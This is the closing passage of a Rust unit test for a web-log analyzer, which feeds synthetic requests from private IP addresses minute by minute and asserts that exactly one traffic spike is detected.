            let t = start + MINUTE * minute;
            for i in 0..requests {
                let ip = format!("10.0.{}.{}", (i / 250) % 250, i % 250 + 1);
                let found = analyzer.observe(&entry(&ip, "/", 200), t, &cfg);
                spikes += found
                    .iter()
                    .filter(|f| matches!(f, Finding::Spike { .. }))
                    .count();
            }
        }
        // The spike minute is judged when the next minute starts.
        let found = analyzer.observe(&entry("10.9.9.9", "/", 200), start + MINUTE * 22, &cfg);
        spikes += found
            .iter()
            .filter(|f| matches!(f, Finding::Spike { .. }))
            .count();
        assert_eq!(spikes, 1);
    }
}
